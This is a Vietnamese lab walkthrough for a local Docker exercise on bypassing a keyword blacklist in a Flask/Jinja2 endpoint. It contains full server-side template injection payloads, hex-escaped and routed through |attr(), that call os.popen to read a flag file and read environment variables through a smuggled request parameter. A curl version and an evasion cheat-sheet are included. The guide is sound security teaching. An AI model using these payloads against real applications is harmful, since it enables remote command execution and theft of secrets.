# CP3 — Phân tích: khi filter phản đòn, né bộ lọc blacklist

> Lab: `lab01-successful-errors` · Bề mặt: ô "Xem trước bình luận" → `GET /safe-render`
> Bloom: Phân tích (Analyze) · Thời lượng: 45–60 phút · Công cụ: Burp Repeater (hoặc `curl`)
> Cần trước: `CP2-Apply.md` (hiểu Blind SSTI, kênh lỗi `str(e)`, chuỗi leo object tới `os`) · Tiếp theo: `CP4-Evaluate.md`
> An toàn: Lab chỉ chạy trên `localhost` trong Docker. Flag là giả. Mọi kỹ thuật ở đây chỉ dùng trong phạm vi lab này.

---

## Đọc trước khi làm: CP3 giải quyết gì?

CP2 tấn công một endpoint ngây thơ. CP3 khó hơn: endpoint lần này có lọc. Nhiệm vụ là phân tích vì sao một blacklist chuỗi *luôn* có khe hở, rồi viết lại cùng một ý đồ tấn công sao cho không một chữ cấm nào lọt vào chuỗi bị bộ lọc quét — mà Jinja vẫn chạy đúng.

Hết phần này, bạn phải tự trả lời được hai câu:

1. Một blacklist từ khóa thực ra chặn được gì, và nó mù ở chỗ nào?
2. Làm sao "cải trang" payload CP2 để filter cho qua nhưng Jinja vẫn chạy đúng?

Giữ nhịp DỰ ĐOÁN → THỬ → GIẢI THÍCH: mỗi bước, tự đoán server trả gì trước khi đọc đáp án.

> Tiêu chí đạt CP3: giải thích được mỗi mẹo né phá đúng chữ cấm nào (ánh xạ), và tách được *tín hiệu phía tấn công quan sát được* (phản hồi HTTP) khỏi *dữ liệu nền chuẩn* (vị trí flag thật). Phần ánh xạ quan trọng hơn payload.

---

## Màn 0 — Chuẩn bị

Vẫn là site MangaVerse, nhưng lần này vào trang chi tiết một truyện và tìm ô "Xem trước bình luận". Bật Burp, để Proxy history ghi traffic. Bấm "Xem trước" một bình luận bất kỳ — trong history hiện một endpoint mới:

```http
GET /safe-render?content=... HTTP/1.1
Host: localhost:5000
```

Chuột phải → Send to Repeater (`Ctrl+R`). Đây là sàn đấu của cả CP3.

---

## Câu hỏi 1 — Endpoint này "có lọc". Nó chặn được gì?

Ở CP2, payload dạng `config...__globals__['os']` rò được ngay trên `/render`. Thử một payload có chứa `os`/`_` ở đây:

Trong Repeater, đặt một payload CP2 bất kỳ (ví dụ đọc `id`) rồi Send.

> Bạn dự đoán gì?
> Nếu `/safe-render` cũng ngây thơ như `/render`, ta lại thấy `500` rò dữ liệu. Nếu nó *có phòng thủ*, phản hồi sẽ khác.

Kết quả: `403` với `Blocked: Suspicious content detected!`. Có một lớp lọc chặn ta lại.

Mở `victim/app.py`, xem `/safe-render` lọc kiểu gì:

```python
blacklist = ['_', 'os', 'system', 'popen', 'eval', 'exec',
             'import', 'class', 'subclasses', 'globals']
if any(b in content.lower() for b in blacklist):
    return '<h3>Blocked: Suspicious content detected!</h3>', 403
result = render_template_string(content)          # nếu lọt filter → vẫn SSTI như CP2
```

Đọc kỹ dòng lọc, nó chỉ làm đúng một việc: hạ `content` về chữ thường rồi tìm chuỗi con thô. Nếu `content` chứa chuỗi `os`, `globals`, `popen`, hay dấu `_`... thì chặn.

> Điểm mù nằm ngay đây. Bộ lọc quét chuỗi thô mà người dùng gửi lên. Nhưng chuỗi thô ta gửi và chuỗi mà Jinja2 thực sự chạy không nhất thiết giống nhau — Jinja còn phải *giải mã* các escape trước khi chạy. Nếu ta viết `os` theo một cách mà bộ lọc đọc ra "không phải os" nhưng Jinja lại hiểu là `os`, thì filter cho qua còn code vẫn chạy. Filter và trình thông dịch bất đồng về "chuỗi này thực ra là gì" — đó chính là khe hở.
>
> (Ghi nhớ ý này: đây đúng là một *parser differential* thu nhỏ — cùng một input, hai thành phần diễn giải khác nhau. Ta sẽ gặp lại nó ở Lab 10.)

> Kết luận Câu hỏi 1: blacklist chỉ quét chuỗi con thô đã lowercased. Nó không hiểu ngữ nghĩa, không giải mã escape. Nhiệm vụ Câu hỏi 2: viết payload sao cho chuỗi thô sạch chữ cấm, nhưng sau khi Jinja giải mã thì vẫn là payload CP2.

---

## Câu hỏi 2 — Viết lại payload CP2 sao cho không dính một chữ cấm nào

Đây là phần đáng giá nhất. Ta không "tìm payload mới" — ta cải trang payload CP2. Cách làm là soi từng chữ cấm và hỏi: *"chữ này chặn mắt xích nào của CP2, và né bằng gì?"*

Nhắc lại chuỗi CP2: `config.__class__.__init__.__globals__['os'].popen(...)`. Blacklist giết nó ở đâu?

- `_` bị cấm → không viết được `__class__`, `__init__`, `__globals__` (toàn dấu `_`).
- `os`, `globals`, `class`, `popen` bị cấm → không viết literal các tên này.

Vậy ta cần hai mẹo, mỗi mẹo hóa giải một loại chặn:

### Mẹo 1 — Đổi từ "chấm thuộc tính" sang filter `|attr("tên")`

Trong Jinja, `object.thuoc_tinh` viết tương đương là `object|attr("thuoc_tinh")`. Khác biệt sống còn: ở dạng `|attr(...)`, tên thuộc tính là một chuỗi — mà chuỗi thì ta *mã hóa* được. Ở dạng chấm, tên thuộc tính là cú pháp cứng, không giấu đi đâu được.

> Vì sao đổi cú pháp lại cứu được ta?
> `lipsum.__globals__` bắt buộc gõ `__globals__` với dấu `_` → dính filter ngay. `lipsum|attr("__globals__")` biến `__globals__` thành giá trị chuỗi — và giá trị chuỗi thì có thể viết bằng escape hex để qua mắt bộ quét. Cú pháp `|attr()` chính là thứ mở đường cho Mẹo 2.

### Mẹo 2 — Viết tên cấm bằng escape hex `\xNN`

Trong chuỗi Python/Jinja, `\x5f` nghĩa là byte `0x5f` = ký tự `_`, còn `\x6f` = `o`. Điều quan trọng: Jinja chỉ giải mã các escape này *khi chạy*, tức là SAU khi bộ lọc đã quét xong chuỗi thô.

Nên ta viết:

| Muốn Jinja hiểu | Viết trong payload | Bộ lọc thấy gì | Có dính blacklist? |
| --- | --- | --- | --- |
| `__globals__` | `"\x5f\x5fgl\x6fbals\x5f\x5f"` | các ký tự `\ x 5 f ...` — không có `_`, chữ `o` bị thay bằng `\x6f` nên không thành chuỗi `globals` | Không |
| `os` | `"\x6fs"` | `\ x 6 f s` — không có chuỗi `os` | Không |
| `popen` | `"p\x6fpen"` | `p \ x 6 f p e n` — không có chuỗi `popen` | Không |

Nói cách khác: bộ lọc nhìn thấy `\x6f`, còn trình thông dịch nhìn thấy `o`. Chúng bất đồng, và ta khai thác đúng chỗ bất đồng đó.

### Ghép lại — đọc lại flag SSTI của CP2, nhưng qua bộ lọc

Ta dùng `lipsum` thay cho `config` làm điểm xuất phát. `lipsum` là một *hàm* toàn cục của Jinja, nên `lipsum|attr("__globals__")` chạm thẳng tới globals của module — ngắn hơn chuỗi `config.__class__.__init__` của CP2.

Một chi tiết nữa: đường dẫn `/app/secret/flag_task2.txt` cũng chứa `_` → phải hex hóa cả nó: `flag\x5ftask2.txt`.

Payload hoàn chỉnh (URL-encode phần `content` bằng `Ctrl+U`):

```http
GET /safe-render?content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("p\x6fpen")("cat /app/secret/flag\x5ftask2.txt")|attr("read")()) }} HTTP/1.1
Host: localhost:5000
```

Đọc payload này như một câu: *"lấy `lipsum`, mở `__globals__`, `.get("os")` ra module os, `.popen("cat …flag_task2.txt")`, `.read()`; bọc tất cả trong `[].index(...)` để ép `ValueError` nhét kết quả vào body 500"* — đúng bộ khung CP2, chỉ khoác áo ngụy trang.

> Bạn dự đoán gì? `content` giờ sạch chữ cấm → filter cho qua; Jinja giải mã hex → chạy đúng như CP2 → `[].index` ép lỗi.

Kết quả: `500`, body rò `FLAG{SSTI_BASIC_...}` — chính cờ task2 của CP2, nhưng lần này lấy được *xuyên qua* bộ lọc. Đây là bằng chứng bộ lọc đã bị vượt.

> Fallback `curl`:
> ```bash
> curl -sG "http://localhost:5000/safe-render" \
>   --data-urlencode 'content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("p\x6fpen")("cat /app/secret/flag\x5ftask2.txt")|attr("read")()) }}'
> ```

> Kết luận Câu hỏi 2: blacklist thua vì nó chặn *hình dạng chữ*, không chặn *ý nghĩa*. Ta né bằng hai mẹo — đổi sang `|attr()` rồi hex hóa mọi tên/đường-dẫn cấm — mỗi mẹo phá đúng một loại chặn.

---

## Bài tập mở rộng (tùy chọn) — Đọc `FLAG_TASK4` qua tham số phụ

> Phần này không bắt buộc để đạt CP3; nó là bài bonus, khớp với "bài tập mở rộng" trong báo cáo (đọc `FLAG_TASK4` mà không dùng ký tự `_` tường minh). Cờ `FLAG_TASK4` là biến môi trường runtime của victim (không plant ra file như task2/task3), tự chấm qua `/check/task4` (không nằm trong cổng hồi quy tự động).

Payload trên nhét đường dẫn thẳng vào `content`. Nhưng nếu giá trị nhạy cảm là tên có chứa `_` (như `FLAG_TASK4`) và ta muốn giữ `content` tuyệt đối sạch, có một mẹo thứ ba:

### Mẹo 3 — Tuồn giá trị cấm qua một tham số khác

Gửi tên `FLAG_TASK4` qua một tham số URL thứ hai `&key=FLAG_TASK4`, rồi trong payload dùng `request.args.key` để đọc lại ở phía server.

> Vì sao mẹo này ăn? Bộ lọc chỉ soi `content`. Tham số `key` nằm ngoài tầm quét. Payload trong `content` hoàn toàn sạch chữ cấm; cái tên nhạy cảm được "giao hàng" qua cửa sau và chỉ ráp lại bên trong server khi chạy. Bài học rộng hơn hex: bộ lọc chặn một đường thì dữ liệu đi đường khác.

Payload hoàn chỉnh (giữ `&key=FLAG_TASK4` ngoài phần encode):

```http
GET /safe-render?content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}&key=FLAG_TASK4 HTTP/1.1
Host: localhost:5000
```

Kết quả: `500`, body rò `FLAG{BYPASS_F1lt3r_...}`. Tự kiểm tùy chọn: `GET /check/task4?flag=FLAG{BYPASS_F1lt3r_...}` → `✅ CORRECT — task4: +25đ`.

> Fallback `curl`:
> ```bash
> curl -sG "http://localhost:5000/safe-render" \
>   --data-urlencode 'content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}' \
>   --data-urlencode 'key=FLAG_TASK4'
> ```

---

## Bài nộp (CP3)

Nộp ảnh Burp Repeater — cùng một bề mặt `/safe-render` cho thấy `403` (payload thô bị chặn) → `500` rò `FLAG{SSTI_BASIC...}` (payload ngụy trang lọt qua bộ lọc). Kèm đoạn giải thích "tại sao" (3–4 câu): blacklist chỉ quét `content` thô nên đổi sang `|attr()` + hex hóa `os`/`popen`/`__globals__`/đường-dẫn là đủ né; và tách rõ *tín hiệu quan sát được* (403 vs 500) khỏi *vị trí flag thật*.

> Tiêu chí chấm: một bài chép đúng payload bypass nhưng không chỉ ra được mỗi mẹo né phá chữ cấm nào thì chưa đạt. Phần *ánh xạ* quan trọng hơn payload. Phần `FLAG_TASK4` là bonus, không tính vào tiêu chí đạt.

> Chuẩn bị cho CP4: bằng chứng "đã vá" ở CP4 dùng request SSTI `/render` của CP2 (đọc `flag_task2`) làm mũi tấn công đối chứng — hãy còn giữ request đó trong Repeater. (Request bypass `/safe-render` ở trên có thể dùng làm đối chứng *phụ*, tùy chọn.)

---

## Câu hỏi thảo luận (CP3)

1. Vì sao blacklist gần như luôn thua "không nhận template / xử lý input as data"? Kể ra ít nhất 3 hướng bypass khác ngoài hex (gợi ý: unicode, nối chuỗi trong Jinja, ký tự lạ, đổi filter).
2. Chi tiết hơn về "parser differential" ở Câu hỏi 1: bộ lọc và Jinja bất đồng về nghĩa của `\x6f`. Còn thành phần nào khác trong một hệ thực tế (WAF, gateway, proxy) cũng có thể bất đồng kiểu này? (nối sang Lab 10)

---

## Phụ lục A — Cheat-sheet tra cứu nhanh

*Bảng để tra khi làm, không phải để đọc theo trình tự.*

### A.1 — Bản đồ né: mỗi chữ cấm ↔ mỗi mẹo

| Chữ cấm giết mắt xích | Mắt xích CP2 bị chặn | Mẹo né |
| --- | --- | --- |
| `_` | `__globals__`, `__class__`, `__init__`, đường dẫn `flag_task2` | filter `\|attr("...")` + hex `\x5f` cho mỗi `_` |
| `globals` | `.__globals__` | hex hóa chữ `o`: `gl\x6fbals` → không thành chuỗi `globals` |
| `os` | `.get("os")` | viết `"\x6fs"` → không thành chuỗi `os` |
| `popen` | `.popen(...)` | viết `"p\x6fpen"` → không thành chuỗi `popen` |
| `class` | `.__class__` | dùng `lipsum` (hàm global) → khỏi cần `__class__` |
| (bonus) giá trị `FLAG_TASK4` (có `_`) | tham số đọc env | tuồn qua `&key=FLAG_TASK4`, đọc bằng `request.args.key` |

### A.2 — Cơ chế hex qua mặt bộ lọc

| Ai xử lý chuỗi | Thấy gì | Lúc nào |
| --- | --- | --- |
| Blacklist (`content.lower()`) | các ký tự thô `\ x 6 f` — không có `os`/`popen`/`globals`/`_` | trước, khi request vừa tới |
| Jinja2 (khi render) | đã giải mã: `o`, `_` → thành `os`, `popen`, `__globals__` | sau, lúc chạy template |
| ⇒ Khe hở | hai bên bất đồng về "chuỗi này là gì" | parser differential |
